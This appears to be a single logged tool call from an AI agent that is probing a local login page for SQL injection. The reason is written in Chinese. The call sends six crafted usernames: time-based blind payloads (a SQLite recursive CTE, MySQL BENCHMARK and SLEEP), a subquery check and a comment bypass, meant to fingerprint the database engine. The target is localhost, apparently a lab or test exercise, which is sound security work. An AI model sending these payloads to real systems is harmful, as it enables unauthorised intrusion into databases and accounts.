# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"用 SQLite 递归 CTE 重负载与 MySQL BENCHMARK/SLEEP 对照, 判断后端数据库类型并验证注入是否存在","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":1,"form":{"password":"x","username":"{{params::row(u)}}"},"fuzztag":true,"max-body-size":0,"max-requests":6,"method":"POST","redirect-times":0,"timeout":30,"url":"http://127.0.0.1:33085/login.php","variables":{"u":["admin","admin' AND 1=(WITH RECURSIVE c(x) AS (SELECT 1 UNION ALL SELECT x+1 FROM c WHERE x\u003c1500000) SELECT count(*) FROM c)-- -","admin' AND BENCHMARK(5000000,MD5(1))-- -","admin' AND SLEEP(3)-- -","admin' AND 1=(SELECT 1 FROM (SELECT 1)x)-- -","admin'-- -"]}},"identifier":"sqli_db_engine_fingerprint"}
```

